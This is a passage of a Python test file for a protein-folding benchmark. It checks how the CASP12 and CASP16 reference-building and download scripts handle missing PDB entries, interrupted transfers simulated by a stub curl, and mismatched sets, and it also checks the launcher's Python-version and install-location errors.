                                                 [(k + 1, t, 40, f"{t}-D1: 1-40", 40, "TBM", "2016-05-04", named[k]) for k, t in enumerate(seq)]))
    write(raw + "/casp12.seq.txt", "".join(f">{t} a made-up protein\n{s}\n" for t, s in seq.items()))
    write(raw + "/targetlist.csv", "Target;Type;Length;Oligo;Entry;Server;Human;QA;Cancelled;Description\n" + "".join(f"{t};All groups;40;A1;2016-05-04;x;x;x;-;a made-up protein\n" for t in seq))
    for k, t in enumerate(seq):
        U.results(f"{raw}/summary/{t}-D1.txt", f"{t}-D1", 40)
        if named[k] == "-":
            write(f"{raw}/dom/{t}-D1.pdb", U.official(seq[t]))
    os.makedirs(raw + "/dom", exist_ok=True)
    return there, build, raw, seq


def test_the_build_of_the_casp12_references_writes_no_set_and_ends_where_an_entry_or_a_download_is_missing():
    """The command the pages give for the references (build_set.py --raw RAW) wrote the set itself again, as it came out.
    Where the nine entries of the PDB could not be fetched, it left their units out, wrote that set of 47 units over the
    repository's 56, removed their references and ended well: `dfb datasets` said `references: all there`, runs folded 32
    targets, and the tables of the published CASP12 runs were over 47 units with nothing to say so. The same where the
    downloads lacked other files (result tables: fewer units; the organisers' files of the units: references from
    another source), and what a transfer that was cut left of an entry was taken for the entry by every later build."""
    needs_numpy()
    import test_untested as U
    d = T.scratch("build_casp12_references")
    there, build, raw, seq = casp12_downloads(d, ["-", "5abc", "9zzz"])
    U.entry(raw + "/pdb/5abc.cif.gz", ("A", "1", seq["T0902"], range(1, 41), 1))                 # (the entry 9zzz is not among the downloads)
    write(there + "/references/T0999-D1.pdb", "END\n")                                           # the reference of a unit of an earlier set

    def holds():
        """What the dataset holds beside its scripts -> {file: (when it was written, its content)}."""
        out = {}
        for dp, _, fn in os.walk(there):
            for f in fn:
                if os.path.relpath(dp, there).split(os.sep)[0] != "build":
                    with open(os.path.join(dp, f), "rb") as g:
                        out[os.path.relpath(os.path.join(dp, f), there)] = (os.stat(os.path.join(dp, f)).st_mtime_ns, g.read())
        return out

    # an entry that cannot be fetched ends the build before anything is written or removed, whichever was asked for
    before = holds()
    assert sorted(before) == ["references/T0999-D1.pdb"]
    for asked in ([], ["--write-set"]):
        code, out, err = build("build_set.py", "--raw", raw, *asked)
        assert code == 1 and "T0903-D1  9zzz  could not be fetched from files.rcsb.org (curl ended with exit code " in err and "Nothing was written" in err, (asked, code, out, err)
        assert holds() == before and "ERR T0903-D1 9zzz" in out and "targets" not in out, (asked, sorted(holds()), out)
    # ... and what a transfer that was cut left is not there under the entry's name for the next build to take
    os.chmod(write(d + "/bin/curl", CUT), 0o755)
    code, out, err = build("build_set.py", "--raw", raw)
    assert code == 1 and "curl ended with exit code 28" in err and sorted(os.listdir(raw + "/pdb")) == ["5abc.cif.gz"] and holds() == before, (code, err, os.listdir(raw + "/pdb"))
    # the entry is there. A dataset without a set has no references to build: the set is written only where that is asked for
    U.entry(raw + "/pdb/9zzz.cif.gz", ("B", "1", seq["T0903"], range(1, 41), 1))
    code, out, err = build("build_set.py", "--raw", raw)
    assert code == 1 and "has no set.json and manifest.json" in err and "--write-set" in err and holds() == before, (code, out, err)
    code, out, err = build("build_set.py", "--raw", raw, "--write-set")
    units = ["T0901-D1", "T0902-D1", "T0903-D1"]
    assert code == 0 and "targets 3 units 3" in out and "3 references written" in out, out + err
    assert sorted(holds()) == ["dropped_units.json", "manifest.json"] + [f"references/{u}.pdb" for u in units] + ["release_dates.txt", "set.json"], sorted(holds())
    assert [(u["unit"], u["source"], u["residues"]) for t in T.read_json(there + "/set.json")["targets"] for u in t["units"]] == \
        [("T0901-D1", "casp_domain", 40), ("T0902-D1", "pdb_renumbered", 40), ("T0903-D1", "pdb_renumbered", 40)]
    # the references of that set, as the pages give the command: they are written, and nothing else is, the set least of all
    whole = holds()
    os.remove(there + "/references/T0902-D1.pdb")
    write(there + "/references/T0999-D1.pdb", "END\n")
    before = holds()
    code, out, err = build("build_set.py", "--raw", raw)
    # (its last words say what the references were held to, the source and the number of residues, and no more: no file of the repository holds their atoms)
    assert code == 0 and "3 references written" in out and "the set is not written again" in out and "they are the ones of the set" not in out, out + err
    assert "each is from the source and has the number of residues that the set of the repository names for its unit (its atoms are as the downloads give them)" in out, out
    after = holds()
    assert {f: v for f, v in after.items() if not f.startswith("references/")} == {f: v for f, v in before.items() if not f.startswith("references/")}, "a file of the set was written"
    assert {f: v[1] for f, v in after.items() if f.startswith("references/")} == {**{f: v[1] for f, v in whole.items() if f.startswith("references/")}, "references/T0999-D1.pdb": b"END\n"}
    # what the build does not hold, and the page says so: where the atoms are. A download with the same residues at other places is written as it comes
    as_it_was = U.official(seq["T0901"])
    for given, same in (("".join(x[:30] + "%8.3f" % (float(x[30:38]) + 1) + x[38:] for x in as_it_was.splitlines(True)), False), (as_it_was, True)):
        write(f"{raw}/dom/T0901-D1.pdb", given)
        code, out, err = build("build_set.py", "--raw", raw)
        assert code == 0 and "3 references written" in out and (holds()["references/T0901-D1.pdb"][1] == whole["references/T0901-D1.pdb"][1]) == same, out + err
    assert "What the build does not hold is where the atoms of a reference are: no file of the repository says it." in text("datasets", "casp12", "README.md")
    # downloads that give another set: said unit by unit, and nothing is written or removed
    before = holds()

    def refused(*said):
        code, out, err = build("build_set.py", "--raw", raw)
        assert code == 1 and "is not the set of the repository" in err and "Nothing was written" in err and all(s in err for s in said), (said, code, out, err)
        assert holds() == before, (said, "something was written or removed")

    os.rename(f"{raw}/summary/T0902-D1.txt", f"{raw}/kept.txt")                                  # a result table that a download did not bring: a unit less
    refused("  T0902-D1: no reference (no result table of the organisers for this unit)\n")
    os.rename(f"{raw}/kept.txt", f"{raw}/summary/T0902-D1.txt")
    os.rename(f"{raw}/dom/T0901-D1.pdb", f"{raw}/kept.pdb")                                      # their file of the unit is not there, their file of the whole target is
    write(f"{raw}/t0/T0901.pdb", U.official(seq["T0901"]))
    refused("  T0901-D1: ref_source 'casp_target_trimmed' (the set: 'casp_domain'), ref_source_detail 'T0901.pdb chain A' (the set: 'T0901-D1.pdb')\n")
    os.rename(f"{raw}/kept.pdb", f"{raw}/dom/T0901-D1.pdb")
    U.entry(raw + "/pdb/9zzz.cif.gz", ("B", "1", seq["T0903"], range(1, 39), 1))                 # the entry has two residues fewer
    refused("  T0903-D1: n_ref_residues 38 (the set: 40)\n")
    with open(raw + "/pdb/9zzz.cif.gz", "wb") as f:                                              # ... or is no file of the PDB at all
        f.write(b"not what was asked for\n" * 100)
    code, out, err = build("build_set.py", "--raw", raw)
    assert code == 1 and f"T0903-D1  9zzz  {raw}/pdb/9zzz.cif.gz cannot be read (" in err and "remove the file" in err and holds() == before, (code, out, err)
    # the pages say both: which command writes what, and that a build of the references ends where the PDB cannot be reached
    page = text("datasets", "casp12", "README.md")
    recipe, rebuilding = page.split("## Rebuilding everything", 1)
    assert "build_set.py --raw RAW  " in recipe and "--write-set" not in recipe.split("```")[1] and "writes the 56 references and nothing else" in recipe and "cannot be fetched" in recipe
    assert rebuilding.count("build_set.py --raw RAW --write-set") == 2 and "build_set.py --raw RAW  " not in rebuilding, "the set is built again with --write-set"
    assert text("datasets", "casp12", "build", "fetch_raw.sh").count("build_set.py --write-set   ") == 2


def test_the_choice_among_entries_of_the_pdb_ends_where_one_cannot_be_fetched():
    """check_scorer.py --choose passed over an entry that could not be fetched and wrote its choice without it: the unit got
    another entry or none, and the next build of the set left it out."""
    T.needs_scorer()                                                    # (check_scorer.py loads the scorer)
    d = T.scratch("choose_casp12")
    there, build, raw, seq = casp12_downloads(d, ["9zzz"])
    write(raw + "/seqsearch.json", "{}")
    stands = write(there + "/accepted_seqsearch.json", json.dumps({"T0901-D1": "9zzz:A"}))
    code, out, err = build("check_scorer.py", "--raw", raw, "--choose")
    assert code == 1 and "1 entries of the PDB could not be fetched or read (unit, entry): T0901-D1 9zzz." in err and "accepted_seqsearch.json is not written" in err, (code, out, err)
    assert T.read_json(stands) == {"T0901-D1": "9zzz:A"} and "accepted:" not in out, out


# Stands for curl before the site of the organisers: a file of the directory SITE is served by the last part of its address (the three pages by the names
# the script gives them; the listing of the result tables is made of the tables there), and every address asked for is noted in ASKED. The transfer of
# the file CUT names is cut: half of it lies where curl was told to write, and curl's code for a time that ran out is the answer.
SITE = '''#!/bin/sh
for a; do address=$a; done
while [ $# -gt 0 ]; do case "$1" in -o) out=$2;; -O) out=$(basename "$address");; esac; shift; done
echo "$address" >> "$ASKED"
name=$(basename "$address")
case "$address" in
    */SUMMARY_TABLES/) for f in "$SITE"/T0*-D*.txt; do echo "<a href=\\"$(basename "$f")\\">$(basename "$f")</a>"; done; exit 0;;
    *targetlist.cgi*) name=targetlist.csv;;
    *domains_summary.cgi*) name=domains_summary.html;;
    *docs.cgi*) name=groups.html;;
esac
if [ "$name" = "$CUT" ]; then head -c $(($(wc -c < "$SITE/$name") / 2)) "$SITE/$name" > "$out"; exit 28; fi
cat "$SITE/$name" > "$out"
'''


def test_a_download_that_was_cut_is_fetched_again_by_the_next_run():
    """fetch_raw.sh of CASP12 wrote every file under its own name and passed over what was there: what a transfer that was
    cut left of an archive or of a result table was taken for the file by every later run. tar failed on the same half
    of the archive each time, and half a table was read as the table; `run it again: it fetches what is missing`, which
    the build of the references and the page of the dataset say of a download that did not finish, did not hold."""
    for program in ("bash", "tar"):
        if not shutil.which(program):
            T.skip("not on this machine: " + program)
    d = T.scratch("fetch_casp12")
    site, asked = os.path.join(d, "site"), os.path.join(d, "asked.txt")
    pages = {"casp12.seq.txt": ">T0901 a made-up protein\n" + T.sequence(901, 40) + "\n", "targetlist.csv": "Target;Type\n" + "T0901;All groups\n" * 50,
             "domains_summary.html": "<table>\n" + "<tr><td>T0901</td></tr>\n" * 50 + "</table>\n", "groups.html": "<table>\n" + "<tr><td>a group</td></tr>\n" * 50 + "</table>\n",
             "T0901-D1.txt": "".join(f"T0901TS{k:03d}_1-D1 {k}\n" for k in range(400)), "T0902-D1.txt": "".join(f"T0902TS{k:03d}_1-D1 {k}\n" for k in range(400))}
    for name, said in pages.items():
        write(os.path.join(site, name), said)
    archives = {"casp12.targets_T0.releaseDec022016.tgz": ("t0", "T0901.pdb"), "casp12.domains_T0.releaseDec022016.tgz": ("dom", "T0901-D1.pdb")}
    for archive, (_, member) in archives.items():
        with tarfile.open(os.path.join(site, archive), "w:gz") as t:
            info = tarfile.TarInfo(member)
            info.size = 40000
            t.addfile(info, io.BytesIO(os.urandom(20000).hex().encode()))
    os.chmod(write(d + "/bin/curl", SITE), 0o755)
    places = {**{name: "summary/" + name if name.startswith("T0") else name for name in pages}, **{a: a for a in archives}}
    address = {"targetlist.csv": "targetlist.cgi?type=csv", "domains_summary.html": "domains_summary.cgi", "groups.html": "docs.cgi?view=groupsbyname"}      # (the last part of a page's address)

    def fetch(raw, cut=""):
        """One run of the script -> (its exit code, what it said, the last part of every address it asked curl for)."""
        open(asked, "w").close()
        code, out, err = run("bash", os.path.join(REPO, "datasets", "casp12", "build", "fetch_raw.sh"), raw,
                             env=dict(os.environ, PATH=d + "/bin" + os.pathsep + os.environ.get("PATH", ""), SITE=site, ASKED=asked, CUT=cut))
        with open(asked) as f:
            return code, out + err, [os.path.basename(x.strip()) for x in f]

    for cut in ("casp12.domains_T0.releaseDec022016.tgz", "T0902-D1.txt"):
        raw = os.path.join(d, "raw_" + cut.split(".")[0])
        # a transfer that is cut ends the script, and what it left does not lie there under the file's name
        code, said, calls = fetch(raw, cut)
        assert code == 28 and not os.path.exists(os.path.join(raw, places[cut])), (cut, code, said, sorted(os.listdir(raw)))
        # the next run asks for that file again and for nothing that is whole, and ends well: every file is as the site has it
        whole = [name for name in places if os.path.exists(os.path.join(raw, places[name]))]
        code, said, calls = fetch(raw)
        assert code == 0 and f"done: {raw} (2 result tables)" in said, (cut, code, said)
        assert calls.count(cut) == 1 and len(whole) >= 2 and not set(calls) & {address.get(name, name) for name in whole}, (cut, whole, calls)
        for name, place in places.items():
            with open(os.path.join(site, name), "rb") as f, open(os.path.join(raw, place), "rb") as g:
                assert f.read() == g.read(), (cut, name)
        assert all(os.listdir(os.path.join(raw, where)) == [member] for where, member in archives.values())
        assert not [f for _, _, files in os.walk(raw) for f in files if f.endswith(".part")]
        # ... and a run on what is whole asks for the listing of the tables alone
        code, said, calls = fetch(raw)
        assert code == 0 and calls == [""], (cut, code, said, calls)
    # which is what the page and the build of the references say of a download that did not finish
    assert "run it again: it fetches what is missing" in text("datasets", "casp12", "README.md") and "run it again (it fetches what is missing)" in text("datasets", "casp12", "build", "build_set.py")


SITE16 = '''#!/bin/sh
for a; do address=$a; done
while [ $# -gt 0 ]; do case "$1" in -o) out=$2;; -O) out=$(basename "$address");; esac; shift; done
echo "$address" >> "$ASKED"
name=$(basename "$address")
event=$(basename "$(dirname "$address")")
case "$address" in
    *domains_summary.cgi*) name=${event}_domains_summary.html;;
    *docs.cgi*) name=${event}_groups.html;;
    *zscores_final.cgi*) name=${event}_zscores.html;;
esac
echo "$name" >> "$ASKED.names"
if [ "$name" = "$CUT" ]; then head -c $(($(wc -c < "$SITE/$name") / 2)) "$SITE/$name" > "$out"; exit 28; fi
cat "$SITE/$name" > "$out"
'''


def test_a_download_of_the_casp16_files_that_was_cut_is_fetched_again_by_the_next_run():
    """fetch_raw.sh of CASP16, the first of the two commands that get the reference structures, wrote every file under its
    own name and passed over what was there, as the one of CASP12 did: what a transfer that was cut left of an archive
    was taken for the archive by every later run, and tar failed on the same half of it each time; half a page of the
    organisers' tables was kept, and the next run ended well with it."""
    for program in ("bash", "tar"):
        if not shutil.which(program):
            T.skip("not on this machine: " + program)
    d = T.scratch("fetch_casp16")
    site, asked = os.path.join(d, "site"), os.path.join(d, "asked.txt")
    pages = {"casp15.seq.txt": ">T1104 a made-up protein\n" + T.sequence(1104, 40) + "\n", "casp16.T1.seq.txt": ">T1201 a made-up protein\n" + T.sequence(1201, 40) + "\n",
             "CASP16_prot_domains.scores.csv": "Target,NP\n" + "T1201-D1,40\n" * 60}
    for event in ("casp15", "casp16"):
        for page in ("domains_summary", "groups", "zscores"):
            pages[f"{event}_{page}.html"] = f"<table>\n<!-- {event} {page} -->\n" + "<tr><td>a row</td></tr>\n" * 60 + "</table>\n"
    for name, said in pages.items():
        write(os.path.join(site, name), said)
    archives = {"casp15.targets.TS-domains.public_12.20.2022.tar.gz": ("x_casp15", "T1104-D1.pdb"), "casp15.targets.oligo.ALL_09.13.2025.tar.gz": ("c15oligo", "T1104o.pdb"),
                "casp16.targets_monomer.tgz": ("c16mono", "T1201.pdb"), "casp16.targets_monomer_trimmed2domains.tgz": ("c16dom", "T1201-D1.pdb"), "regular.tar.gz": ("x_regular", "T1104-D1.txt")}
    for archive, (_, member) in archives.items():
        with tarfile.open(os.path.join(site, archive), "w:gz") as t:
            info = tarfile.TarInfo(member)
            info.size = 40000
            t.addfile(info, io.BytesIO(os.urandom(20000).hex().encode()))
    os.chmod(write(d + "/bin/curl", SITE16), 0o755)
    files = list(pages) + list(archives)

    def fetch(raw, cut=""):
        """One run of the script -> (its exit code, what it said, the name of every file it asked curl for)."""
        for path in (asked, asked + ".names"):
            open(path, "w").close()
        code, out, err = run("bash", os.path.join(REPO, "datasets", "casp16", "build", "fetch_raw.sh"), raw,
                             env=dict(os.environ, PATH=d + "/bin" + os.pathsep + os.environ.get("PATH", ""), SITE=site, ASKED=asked, CUT=cut))
        with open(asked + ".names") as f:
            return code, out + err, [x.strip() for x in f]

    for cut in ("casp16.targets_monomer_trimmed2domains.tgz", "casp16_domains_summary.html"):
        raw = os.path.join(d, "raw_" + cut.split(".")[0])
        # a transfer that is cut ends the script, and what it left does not lie there under the file's name
        code, said, calls = fetch(raw, cut)
        assert code == 28 and not os.path.exists(os.path.join(raw, cut)), f"{cut}: exit code {code}; under its name lies what the cut transfer left: {sorted(os.listdir(raw))}\n{said}"
        # the next run asks for that file again and for nothing that is whole, and ends well: every file is as the site has it
        whole = [name for name in files if os.path.exists(os.path.join(raw, name))]
        code, said, calls = fetch(raw)
        assert code == 0 and f"done: {raw}" in said, (cut, code, said)
        assert calls.count(cut) == 1 and len(whole) >= 5 and not set(calls) & set(whole), (cut, whole, calls)
        for name in files:
            with open(os.path.join(site, name), "rb") as f, open(os.path.join(raw, name), "rb") as g:
                assert f.read() == g.read(), (cut, name)
        assert all(os.listdir(os.path.join(raw, where)) == [member] for where, member in archives.values())
        assert not [f for _, _, found in os.walk(raw) for f in found if f.endswith(".part")]
        # ... and a run on what is whole asks for nothing
        code, said, calls = fetch(raw)
        assert code == 0 and calls == [], (cut, code, said, calls)
    # which is what the page of the dataset says of a download that did not finish
    assert "run it again: it fetches what is missing" in " ".join(text("datasets", "casp16", "README.md").split())


# ------------------------------------------------------------------------------------------------ the launcher and the package
def test_an_old_python_and_a_package_without_its_checkout_get_one_sentence():
    import tomllib
    from dfbench import __main__ as M
    with open(os.path.join(REPO, "pyproject.toml"), "rb") as f:
        project = tomllib.load(f)["project"]
    # one oldest Python, said alike where a person reads it and where a program asks
    assert tuple(int(x) for x in re.fullmatch(r">=\s*(\d+)\.(\d+)", project["requires-python"]).groups()) == M.PYTHON == (3, 11)
    assert "(3.11 or newer;" in text("dfb") and '"3.11"' in text(".github", "workflows", "tests.yml"), "the launcher names it, the workflow runs the tests under it"
    env = {k: v for k, v in os.environ.items() if k != "PYTHONPATH"}
    env.update(PYTHONPATH=REPO, PYTHONDONTWRITEBYTECODE="1")
    old = ("import runpy, sys\nsys.version_info = (3, 10, 12, 'final', 0)\nsys.argv = ['dfb', '--version']\n"
           "try:\n    runpy.run_module('dfbench', run_name='__main__')\nexcept SystemExit as ex:\n    print('ENDED', ex.code)\nprint('the command line was loaded:', 'dfbench.cli' in sys.modules)\n")
    code, out, err = run(sys.executable, "-c", old, env=env)
    assert re.search(r"ENDED Dream-Folding-Bench needs Python 3\.11 or newer; this is Python 3\.10 \(\S+\)\. Name a newer one: DFB_PYTHON=", out), out + err
    assert "the command line was loaded: False" in out and "Traceback" not in err, out + err
    # the package alone, as `pip install .` puts it into an environment: no agents, datasets and task text beside it
    site = os.path.join(T.scratch("installed"), "site-packages")
    shutil.copytree(os.path.join(REPO, "dfbench"), site + "/dfbench", ignore=shutil.ignore_patterns("__pycache__", "bin"))
    env["PYTHONPATH"] = site
    said = f"this dfb is installed without its checkout: {site} has no agents/, datasets/, prompts/, and the benchmark reads them from beside its code. Install it from a checkout with `pip install -e .`, or run ./dfb there."
    for argv in (["agents"], ["datasets"], ["run", "-a", "baseline-extended", "-m", "none"], ["--version"]):
        code, out, err = run(sys.executable, "-m", "dfbench", *argv, env=env)
        assert code == 1 and err.strip() == said and not out.strip(), (argv, out, err)
    # ... and the command `dfb` of an installed package is that same entry
    assert project["scripts"]["dfb"] == "dfbench.__main__:main" and callable(M.main)
    code, out, err = run(sys.executable, "-c", "import sys\nfrom dfbench.__main__ import main\nsys.argv = ['dfb', 'agents']\nsys.exit(main())\n", env=env)
    assert code == 1 and err.strip() == said, out + err
    # in the checkout the same entry answers
    env["PYTHONPATH"] = REPO
    code, out, err = run(sys.executable, "-c", "import sys\nfrom dfbench.__main__ import main\nsys.argv = ['dfb', '--version']\nsys.exit(main())\n", env=env)
    assert code == 0 and out.startswith("dream-folding-bench "), out + err
    # The installed command under a Python without the scorer's libraries, on a machine that has the Python of the sessions:
    # it goes on under that one, which must be told where the package lies. (The launcher names the place in PYTHONPATH; an
    # installed command has none, and its Python finds the checkout by its own list.) Here: a Python without its installed
    # packages (-S), the checkout on its own list alone, given in another directory; a stand-in for the sessions' Python.
    rt = os.path.join(T.scratch("installed_other_python"), "rt")
    os.chmod(write(rt + "/bin/python", f"#!/bin/sh\nexec {shlex.quote(sys.executable)} \"$@\"\n"), 0o755)
    lean = {k: v for k, v in os.environ.items() if k not in ("PYTHONPATH", "DFB_REEXEC")}
    lean.update(RUNTIME=rt, PYTHONDONTWRITEBYTECODE="1")
    entry = f"import sys\nsys.path.insert(0, {REPO!r})\nfrom dfbench.__main__ import main\nsys.argv = ['dfb', '--version']\nsys.exit(main())\n"
    if run(sys.executable, "-S", "-c", "import numpy", env=lean)[0] != 0:          # (a Python that has numpy among its own modules cannot make the case)
        code, out, err = run(sys.executable, "-S", "-c", entry, env=lean)
        assert code == 0 and out.startswith("dream-folding-bench ") and "No module named" not in err, out + err


def newer_than_3_11(source):
    """What a source holds that Python 3.12 reads and Python 3.11 does not -> [(line, what)]. Under Python 3.11 itself: what
    it cannot compile. Under a newer one: the grammar of 3.11 (ast), and inside the replacement fields of f-strings what
    only the newer reading of them allows (a backslash, a comment, a quote of the enclosing kind, a line break in a
    one-line f-string)."""
    if sys.version_info[:2] < (3, 12):
        try:
            compile(source, "<source>", "exec")
            return []
        except SyntaxError as ex:
            return [(ex.lineno, ex.msg)]
    out = []
    try:
        ast.parse(source, feature_version=(3, 11))
    except SyntaxError as ex:
        out.append((ex.lineno, ex.msg))
    open_strings = []                                                   # of every f-string that is open: [its quote, how deep in its fields, its line]
    for t in tokenize.generate_tokens(io.StringIO(source).readline):
        if t.type == tokenize.FSTRING_START:
            quote = t.string.lstrip("rRfFbBuU")
            if open_strings and open_strings[-1][1] > 0 and quote[0] == open_strings[-1][0][0] and len(quote) >= len(open_strings[-1][0]):
                out.append((t.start[0], "an f-string inside an f-string, with the same quote"))
            open_strings.append([quote, 0, t.start[0]])
        elif t.type == tokenize.FSTRING_END:
            open_strings.pop()
        elif open_strings:
            quote, depth, line = open_strings[-1]
            if t.type == tokenize.OP and t.string == "{":
                open_strings[-1][1] += 1
            elif t.type == tokenize.OP and t.string == "}":
                open_strings[-1][1] -= 1
            elif t.type != tokenize.FSTRING_MIDDLE and depth > 0:
                if "\\" in t.string:
                    out.append((t.start[0], f"a backslash inside a replacement field of the f-string of line {line}"))
                if t.type == tokenize.COMMENT:
                    out.append((t.start[0], "a comment inside a replacement field"))
                if t.type == tokenize.STRING and len(quote) == 1 and t.string.lstrip("rRbBuU")[0] == quote:
                    out.append((t.start[0], "a string with the quote of its f-string inside a replacement field"))
                if t.type in (tokenize.NL, tokenize.NEWLINE) and len(quote) == 1:
                    out.append((t.start[0], "a line break inside a replacement field of a one-line f-string"))
    return out


def python_files():
    """Every Python file of the repository but other people's code and what runs write: [path relative to the repository]."""
    out = []
    for dp, dn, fn in os.walk(REPO):
        dn[:] = [x for x in dn if x not in (".git", "vendor", "results", "runs", "replays", "__pycache__", "references", "context")]
        out += [os.path.relpath(os.path.join(dp, f), REPO) for f in fn if f.endswith(".py")]
    return sorted(out)


def test_python_3_11_can_read_every_file():
    # the reading itself, on lines that only a newer Python takes ...
    for bad in ('x = f"{a.replace(B, "<\\\\/")}"\n', "x = f'{d['k']}'\n", 'x = f"{a:{"w"}}"\n', 'x = f"{\na}"\n', 'x = f"""{f"""{a}"""}"""\n', 'x = f"""{a  # why\n}"""\n',
                "type Row = tuple[int, str]\n"):
        assert newer_than_3_11(bad), bad
    for good in ('x = f"{a.replace(B, C)} \\n {d[\'k\']!r:>{w}} {{}}"\n', 'x = f"""{a\n + b} "quoted" {d["k"]}"""\n', "x = f'{a}' f\"{b}\" '\\\\'\n", 'y = rf"\\d{n}"\n'):
        assert not newer_than_3_11(good), (good, newer_than_3_11(good))
    # ... and every file of the repository
    files = python_files()
    assert len(files) > 100 and "dfbench/cli.py" in files and "scripts/data/get_seqdb.py" in files, len(files)
    found = [(f, line, what) for f in files for line, what in newer_than_3_11(text(f))]
    assert not found, "Python 3.11 (pyproject.toml: requires-python) cannot read:\n" + "\n".join(f"  {f}:{line}: {what}" for f, line, what in found)


if __name__ == "__main__":
    T.main(globals())
